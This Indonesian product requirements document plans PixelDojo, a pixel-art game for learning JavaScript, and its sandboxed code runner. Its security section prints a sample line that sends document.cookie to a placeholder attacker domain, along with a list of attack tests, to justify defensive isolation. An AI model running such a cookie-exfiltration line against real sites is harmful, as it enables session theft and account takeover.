# PRD — PixelDojo

**Belajar HTML, CSS, dan JavaScript lewat game bertingkat, UI pixel art.**

Versi dokumen: 1.0 · Status: **Draf untuk persetujuan** · Budget: **$0**

---

## 1. Ringkasan

PixelDojo adalah aplikasi web tempat orang belajar bahasa pemrograman dengan
**mengerjakan tantangan kode**, bukan menonton video. Setiap tantangan punya
target visual yang jelas ("buat kotak ini jadi biru dan berukuran 100×100"),
pemain menulis kode di editor, dan hasilnya **langsung tampil** di sebelahnya.
Sistem memeriksa hasil itu secara otomatis, tanpa manusia.

Referensi bentuk: [codecombat.com](https://codecombat.com/) — tetapi dengan dua
perbedaan yang disengaja:

1. **Fokus ke hasil visual** (HTML/CSS/DOM), bukan menggerakkan karakter di peta.
2. **Bergaya pixel art retro** di seluruh layar, konsisten dengan proyek
   LaprakGen yang sudah dimiliki pemilik.

### Masalah yang dipecahkan

Belajar pemrograman web dari tutorial punya satu kelemahan besar: orang
**membaca** kode, bukan **membuat** sesuatu. Mereka merasa paham, lalu bingung
saat harus mulai sendiri. Tantangan kecil dengan hasil yang terlihat langsung
menutup jarak itu — pemain melihat akibat kodenya dalam sekejap.

### Yang TIDAK dilakukan aplikasi ini

Daftar ini sama pentingnya dengan daftar fitur, karena mencegah PRD melebar:

- **Bukan** kursus video.
- **Bukan** editor kode profesional (tidak ada terminal, npm, atau multi-file).
- **Bukan** tempat menjalankan proyek nyata — semua kode berjalan di sandbox
  yang dihapus setelah level selesai.
- **Bukan** platform berbagi kode antar pengguna. Tidak ada kode orang lain yang
  bisa dijalankan di browser pemain (lihat §9).
- **Tidak** memakai AI untuk menilai jawaban. Penilaian deterministik.

---

## 2. Istilah (WAJIB dibaca sebelum bagian lain)

Tiga kata ini dipakai dengan arti yang sangat spesifik. Mencampurkannya membuat
seluruh dokumen ini salah.

| Istilah | Arti | Jumlah |
|---|---|---|
| **Tingkat** | Kemahiran **pemain**. Tingkat 1 = pemula mutlak, Tingkat 8 = mahir | **8** |
| **Level** | Satu tantangan yang harus diselesaikan | **100 per Tingkat → 800 total** |
| **Bahasa** | HTML, CSS, JavaScript | 3 (MVP: **JavaScript saja**) |
| **Bab** | Pengelompokan 10 Level di dalam satu Tingkat | 10 per Tingkat |

### Aturan naik Tingkat

Pemain **naik dari Tingkat N ke Tingkat N+1 setelah menyelesaikan 100 Level**
di Tingkat N. Tidak ada ujian terpisah, tidak ada cara melompati Level.

> **Ini penafsiran atas permintaan pemilik** ("level untuk user 1-8, di
> masing-masing level user menyelesaikan 100 level"). Bila maksud sebenarnya
> berbeda — misalnya 100 Level itu untuk seluruh permainan, bukan per Tingkat —
> dokumen ini harus direvisi sebelum dikerjakan.

### Kurva kemahiran per Tingkat

Ini yang membuat "materi harus sesuai" bisa diperiksa, bukan sekadar dijanjikan.
Setiap Tingkat punya **batas kemampuan** yang jelas. Level di luar batas itu
**dilarang** muncul di Tingkat tersebut.

| Tingkat | Nama | Yang BOLEH muncul | Yang DILARANG muncul |
|---|---|---|---|
| 1 | Pemula | `console.log`, variabel `let`, tipe data dasar, `+ - * /`, `if` sederhana, string | fungsi, loop, array, objek, DOM |
| 2 | Dasar | `function`, parameter, `return`, `&&` `\|\|` `!`, `else if` | loop, array, objek, DOM |
| 3 | Menengah | `for`, `while`, `break`, `continue`, perbandingan berantai | array method, objek bersarang, DOM |
| 4 | Lanjutan | array, indeks, `.length`, `push`, `.pop`, `for...of` | `.map`/`.filter`/`.reduce`, objek, DOM |
| 5 | Terampil | objek, properti, `.map`, `.filter`, `.reduce`, destructuring dasar | DOM, closure, async |
| 6 | Mahir | DOM `querySelector`, `textContent`, `classList`, `style`, event `click` | async/await, `fetch`, class |
| 7 | Ahli | `class`, `this`, closure, `try/catch`, `Promise`, `async`/`await` | `fetch`, modul, DOM lanjutan |
| 8 | Master | Semua di atas + `fetch` (dimock), modul, rekursi, pola lanjutan | — |

**Aturan penegakan:** setiap Level menyimpan `tingkat` dan `konsep[]`. Ada tes
otomatis yang **menolak Level** bila kodenya memakai konsep di luar batas
Tingkat itu. Pemain tidak bisa menemui `array.map` di Tingkat 2.

---

## 3. Tujuan & Ukuran Keberhasilan

### Tujuan produk

1. Pemain menyelesaikan Level pertamanya **di bawah 60 detik** sejak membuka
   aplikasi, tanpa membuat akun.
2. Pemain yang sudah masuk bisa **melanjutkan dari Level terakhir** di perangkat
   mana pun.
3. Setiap Level punya **satu tujuan yang bisa dinyatakan dalam satu kalimat**
   dan **satu pemeriksaan otomatis** yang tidak ambigu.

### Ukuran keberhasilan (diukur, bukan dikira)

| Ukuran | Target |
|---|---|
| Pemain baru menyelesaikan Level 1 | ≥ 70% |
| Waktu sampai Level 1 selesai | < 60 detik (median) |
| Pemain yang lanjut ke Level 2 | ≥ 60% |
| Kesalahan penilaian (benar dinyatakan salah, atau sebaliknya) | **0** — diuji dengan tes otomatis |
| Waktu muat halaman Level (di Vercel) | < 2 detik |

---

## 4. Pemain & Perjalanan

### Siapa pemainnya

- **Pemula total** — belum pernah menulis kode. Butuh kemenangan cepat.
- **Pelajar** — sudah tahu sedikit, ingin latihan terstruktur.
- **Orang yang penasaran** — mencoba karena tampilannya menarik, mungkin tidak
  bertahan lama. Karena itu Level 1 harus bisa dicoba **tanpa akun**.

### Perjalanan pemain baru

```
Buka situs
  → Layar pembuka pixel art (maskot, tombol MULAI)
  → Pilih bahasa (MVP: JavaScript aktif, HTML/CSS "segera hadir")
  → Level 1 langsung terbuka — TANPA login
  → Menulis 1 baris kode → tekan JALANKAN
  → Target tercapai → animasi berhasil, "+10 XP"
  → Muncul: "Simpan progresmu?" → login Google
  → Lanjut Level 2, 3, ...
  → Setiap 10 Level: layar "BAB SELESAI"
  → Level 100: layar "NAIK KE TINGKAT 2"
```

**Keputusan disengaja:** login **ditawarkan setelah** pemain merasakan
keberhasilan pertama, bukan dipaksakan di depan. Memaksa login sebelum mencoba
membunuh sebagian besar pemain baru.

---

## 5. Peran & Alur Utama

### Pemain (satu-satunya peran di MVP)

| Aksi | Hasil |
|---|---|
| Pilih bahasa | Menampilkan peta Level bahasa itu |
| Pilih Level yang terbuka | Membuka editor + target |
| Tekan JALANKAN | Kode dijalankan di sandbox, hasil tampil di panel target |
| Tekan PERIKSA | Sistem menilai; bila lulus → Level selesai |
| Tekan PETUNJUK | Menampilkan petunjuk bertahap (tidak mengurangi XP) |
| Login Google | Progres tersimpan di akun |

**Tidak ada peran admin di MVP.** Level dimasukkan lewat file seed (lihat §8).

### Alur menilai satu Level

```
Pemain tulis kode
  → JALANKAN: kode dimasukkan ke <iframe sandbox> + worker
  → Panel target menampilkan hasil
  → PERIKSA: pemeriksa membaca hasil (bukan kodenya) dan memutuskan LULUS/GAGAL
  → LULUS: Level ditandai selesai, XP ditambah, Level berikut terbuka
  → GAGAL: pesan spesifik ("kotaknya biru, tapi ukurannya masih 50×50")
```

**Prinsip penting:** pemeriksa membaca **hasil**, bukan kode. "Buat kotak biru"
lulus dengan `style="background:blue"` maupun `classList.add('biru')`. Yang
dinilai hasilnya, bukan cara menulisnya. Ini membuat pemain bebas berekspresi
dan mencegah penilaian rapuh terhadap variasi penulisan.

---

## 6. Fitur per Prioritas

### 6.1 WAJIB — MVP (JavaScript, Tingkat 1–2, 200 Level)

| # | Fitur | Keterangan |
|---|---|---|
| F-01 | Layar pembuka pixel art | Maskot bergerak, tombol MULAI |
| F-02 | Peta Level | 100 Level per Tingkat, yang terkunci terlihat tapi tidak bisa dibuka |
| F-03 | Editor kode | Sorot sintaks JS, nomor baris, tombol JALANKAN/PERIKSA |
| F-04 | Sandbox penjalan kode | Wajib: ketat, tanpa jaringan (§9) |
| F-05 | Panel target + pemeriksa | Membaca hasil sandbox, memutuskan lulus/gagal |
| F-06 | Pesan gagal spesifik | Menyebut apa yang salah, bukan "belum tepat" |
| F-07 | Petunjuk bertahap | 3 tingkat petunjuk per Level |
| F-08 | Progres tanpa login | Disimpan di browser sementara |
| F-09 | Login Google | Menawarkan penyimpanan permanen |
| F-10 | Simpan progres ke database | Per akun, bisa dilanjutkan di perangkat lain |
| F-11 | XP + Tingkat | XP naik per Level, Tingkat naik tiap 100 Level |
| F-12 | Layar BAB SELESAI | Muncul tiap 10 Level |
| F-13 | UI pixel art konsisten | Semua layar, tanpa kecuali |

### 6.2 MENYUSUL — setelah MVP terbukti dipakai

| # | Fitur | Alasan ditunda |
|---|---|---|
| F-20 | Bahasa HTML | Perlu pemeriksa berbasis DOM (beda dari JS) |
| F-21 | Bahasa CSS | Perlu pemeriksa berbasis gaya terhitung |
| F-22 | Tingkat 3–8 (600 Level) | Konten; harus ditulis dengan kurva di §2 |
| F-23 | Papan peringkat | Perlu pemain dulu |
| F-24 | Lencana pencapaian | Kosmetik, bukan inti |

### 6.3 TIDAK DIKERJAKAN

- Pembayaran / langganan
- Level buatan pengguna
- Menjalankan kode orang lain di browser pemain
- AI sebagai penilai
- Aplikasi seluler native

---

## 7. Arsitektur Teknis

### 7.1 Keputusan: JavaScript/TypeScript, BUKAN Rust

Pemilik menyebut Rust karena ingin "cepat". Ini perlu dijawab terus terang.

**Rust tidak bisa menjadi backend di Vercel.** Vercel menjalankan Node.js dan
Serverless Functions berbasis JavaScript/TypeScript. Rust hanya bisa hadir di
Vercel sebagai WebAssembly yang dikirim ke browser — dan di sana ia **tidak
memberi kecepatan yang berarti** untuk pekerjaan yang kita lakukan.

**Di mana "cepat" sebenarnya dibutuhkan di aplikasi ini?**

| Pekerjaan | Di mana berjalan | Beban |
|---|---|---|
| Menjalankan kode pemain | **Browser** pemain | Ringan — puluhan baris |
| Memeriksa hasil | **Browser** pemain | Ringan — beberapa perbandingan |
| Memuat daftar Level | Server (Vercel) | Ringan — dibaca sekali |
| Menyimpan progres | Server (Vercel) | Ringan — satu tulisan per Level |

Tidak ada satu pun yang butuh Rust. Yang butuh perhatian justru **keamanan**
sandbox, dan itu dicapai lewat desain, bukan lewat bahasa.

**Kesimpulan:** TypeScript di Next.js. Satu bahasa untuk seluruh tumpukan,
deploy langsung ke Vercel, gratis, dan bisa mulai hari ini.

### 7.2 Tumpukan

| Lapisan | Pilihan | Alasan |
|---|---|---|
| Kerangka | **Next.js + TypeScript** | Sama seperti LaprakGen; deploy Vercel gratis |
| Gaya | **Tailwind CSS** | Cepat, konsisten dengan pixel art |
| Database | **PostgreSQL Neon** (free) | Sudah dikenal; 0,5 GB gratis |
| ORM | **Prisma** | Sama seperti LaprakGen |
| Auth | **Auth.js v5 + Google OAuth** | Sama seperti LaprakGen; sudah terbukti jalan |
| Skrip kode pemain | **Web Worker di dalam `<iframe sandbox>`** | Isolasi ganda; lihat §9 |
| Editor | **CodeMirror 6** | Ringan, mendukung sorot JS, gratis |

**Tidak memakai:** Docker, Kubernetes, Redis, layanan berbayar apa pun.

### 7.3 Model data (ringkas)

```
User        id, email, name, image, tingkatSekarang, xp, dibuatPada
Progres     id, userId, levelId, selesaiPada
Level       id, bahasa, tingkat, bab, nomor, judul, instruksi,
            kodeAwal, solusiAcuan, konsep[], pemeriksa, petunjuk[],
            xpDitawarkan
```

`Level.pemeriksa` disimpan sebagai data, bukan kode bebas:
`{ tipe: "dom", selektor: "#kotak", harapan: { warna: "biru", lebar: 100 } }`.
Dengan begitu pemeriksa bisa ditinjau dan diuji tanpa menjalankan apa pun.

### 7.4 Rute utama

| Rute | Isi |
|---|---|
| `/` | Layar pembuka pixel art |
| `/peta/[bahasa]` | Peta 100 Level untuk Tingkat yang sedang dijalani |
| `/level/[id]` | Editor + target + pemeriksa |
| `/profil` | Tingkat, XP, progres |

---

## 8. Rencana Konten — 800 Level

### Masalahnya jujur

Menulis 800 Level secara manual butuh **berbulan-bulan**. Menjanjikan 800 Level
lalu menyerahkan 40 berarti PRD ini bohong. Karena itu pendekatannya bertingkat.

### Cara kerjanya

**Langkah 1 — Tulis 200 Level untuk Tingkat 1–2 (MVP).**
Setiap Level ditulis tangan: instruksi, kode awal, solusi acuan, pemeriksa,
3 petunjuk.

**Langkah 2 — Pola + variasi untuk Tingkat 3–8.**
Setiap Level ditulis sebagai **pola** dengan parameter. Contoh pola:

```
Pola: "Ubah warna berdasarkan kondisi"
Parameter: { warnaA, warnaB, ambang, namaVariabel }
```

Dari satu pola lahir 8–12 variasi. **Tidak ada Level yang pemeriksanya
berbeda dari pola** — hanya angkanya yang berubah. Ini yang menjaga kualitas:
yang ditinjau manusia adalah **polanya** (sekitar 80 pola), bukan 800 Level
individual.

**Langkah 3 — Pagar kualitas otomatis.**
Tes yang WAJIB lulus sebelum Level masuk database:

1. **Solusi acuan harus lulus pemeriksanya sendiri.**
   Kalau tidak, pemeriksanya salah — bukan pemainnya.
2. **Kode yang salah harus gagal.** Diuji dengan 3–5 jawaban keliru yang wajar.
3. **Konsep sesuai Tingkat** — tidak boleh ada `map` di Tingkat 2.
4. **Tidak ada Level kembar** — pemeriksa identik dengan Level lain di Tingkat
   yang sama ditolak.

### Pembagian Tingkat

| Tingkat | Level | Ditulis | Target |
|---|---|---|---|
| 1–2 | 200 | Manual + pola | **MVP** |
| 3–4 | 200 | Pola | Setelah MVP |
| 5–6 | 200 | Pola | Setelah MVP |
| 7–8 | 200 | Pola + tinjauan manual | Setelah MVP |

---

## 9. Keamanan — Bagian Paling Kritis

### Ancaman yang nyata

Kode pemain berjalan di **halaman yang sama** dengan sesi login mereka. Tanpa
isolasi, kode sederhana seperti ini sudah cukup untuk mencuri akun:

```js
fetch("https://situs-penyerang.com/?c=" + document.cookie);
```

Karena itu isolasi **bukan fitur tambahan** — ia syarat agar aplikasi boleh ada.

### Empat lapis isolasi

| Lapis | Cara | Mencegah |
|---|---|---|
| 1 | `<iframe sandbox="allow-scripts">` — **tanpa** `allow-same-origin` | Akses ke cookie, localStorage, dan DOM halaman induk |
| 2 | Kode dijalankan di **Web Worker** | Memblokir halaman bila kode macet di loop tak berujung |
| 3 | **Content Security Policy** ketat: `connect-src 'none'` di dalam iframe | Mengirim data keluar lewat `fetch`/`XMLHttpRequest` |
| 4 | **Batas waktu 3 detik**, worker dimatikan paksa | Loop tak berujung membekukan aplikasi |

**Tanpa `allow-same-origin` adalah kuncinya.** Dengan atribut itu dilepas,
iframe mendapat origin yang unik dan tidak bisa membaca apa pun milik aplikasi
induk — termasuk cookie sesi.

### Aturan tambahan

- Kode pemain **tidak pernah** dikirim ke server. Semua di browser.
- Halaman Level **tidak** memuat kode dari pengguna lain.
- `GEMINI_API_KEY`-style rahasia apa pun tidak pernah ada di klien.

### Yang diuji otomatis

- Kode yang mencoba `document.cookie` **gagal** dan tidak merusak apa pun.
- Kode yang mencoba `fetch` ke domain luar **diblokir**.
- Kode `while(true){}` **dimatikan setelah 3 detik**, aplikasi tetap responsif.
- Kode yang mencoba `parent.document` **ditolak**.

---

## 10. UI — Pixel Art di Semua Layar

### Prinsip

1. **Tidak ada satu layar pun** yang tampil sebagai halaman web biasa.
2. **Maskot** hadir dan bisa diklik di setiap layar (bereaksi saat Level
   selesai, saat gagal, dan saat pemain diam lama).
3. **Font pixel**, tanpa penghalusan. Gambar diskalakan dengan
   `image-rendering: pixelated`.
4. **Umpan balik seketika**: setiap tombol memberi respons visual < 100 ms.

### Palet

Warna terbatas (8–12), kontras tinggi, latar gelap agar nyaman lama.

### Layar yang wajib ada

| Layar | Isi |
|---|---|
| Pembuka | Judul, maskot, MULAI |
| Pilih bahasa | JavaScript aktif; HTML/CSS "segera hadir" — jujur, bukan disembunyikan |
| Peta Level | 100 kotak Level, terkunci/terbuka/selesai jelas berbeda |
| Level | Kiri: instruksi + editor. Kanan: target + hasil |
| Berhasil | Animasi, XP, tombol LANJUT |
| Gagal | Pesan spesifik + petunjuk |
| BAB SELESAI | Perayaan setiap 10 Level |
| Naik Tingkat | Perayaan setiap 100 Level |
| Profil | Tingkat, XP, jumlah Level selesai |

---

## 11. Di Luar Cakupan (dengan alasan)

| Hal | Alasan |
|---|---|
| Rust / WebAssembly | Tidak memberi kecepatan yang dibutuhkan; menambah kerumitan besar |
| Menjalankan kode di server | Butuh container berbayar; melanggar batas $0 |
| HTML & CSS di MVP | Pemeriksanya berbeda; menunda JavaScript yang jadi prioritas |
| Tingkat 3–8 di MVP | Konten; harus ditulis dengan pagar kualitas §8 |
| Admin panel | Level dimasukkan lewat seed; admin belum dibutuhkan |
| Papan peringkat | Tidak ada gunanya sebelum ada pemain |

---

## 12. Risiko

| Risiko | Dampak | Penanganan |
|---|---|---|
| **Sandbox bocor** | Akun pemain bisa diambil alih | 4 lapis isolasi (§9) + tes otomatis yang mencoba menyerang |
| **Pemeriksa salah menilai** | Pemain frustrasi, kepercayaan hilang | Setiap Level diuji: solusi acuan lulus, jawaban keliru gagal |
| **Konten 800 Level tidak selesai** | Janji tidak ditepati | MVP hanya 200 Level; sisanya pola + pagar kualitas |
| **Pemain bosan** | Tidak ada yang kembali | Umpan balik < 100 ms, petunjuk bertahap, perayaan tiap 10 Level |
| **Batas waktu Vercel Hobby** | Halaman gagal saat ramai | Penilaian di browser; server hanya membaca/menulis baris |

---

## 13. Urutan Pengerjaan

| Tahap | Isi | Selesai bila |
|---|---|---|
| 0 | Kerangka Next.js, pixel art dasar, deploy kosong ke Vercel | Halaman pembuka tampil di domain Vercel |
| 1 | Sandbox + pemeriksa + **tes serangan** | 4 tes keamanan §9 lulus |
| 2 | Editor + panel target + alur Level | Satu Level bisa dimainkan ujung ke ujung |
| 3 | 200 Level Tingkat 1–2 + pagar kualitas | Semua Level lulus tes §8 |
| 4 | Progres, XP, Tingkat, login Google | Progres bertahan setelah ganti perangkat |
| 5 | Peta Level, BAB SELESAI, Naik Tingkat | Seluruh perjalanan pemain bisa dilalui |

**Tahap 1 dikerjakan sebelum tahap lain.** Bila sandbox tidak aman, tidak ada
gunanya membangun 200 Level di atasnya.

---

## 14. Pertanyaan yang Masih Terbuka

Hal-hal ini **belum diputuskan** dan memengaruhi pekerjaan:

1. **Nama aplikasi.** "PixelDojo" hanya usulan. Butuh keputusan pemilik.
2. **Penafsiran 100 Level per Tingkat.** Bila maksud pemilik berbeda, §2 harus
   direvisi sebelum tahap 3.
3. **Apakah progres tanpa login ikut dipindahkan** saat pemain akhirnya login,
   atau mulai dari nol di akun?
4. **Bahasa Inggris?** PRD ini mengasumsikan seluruh antarmuka berbahasa
   Indonesia.
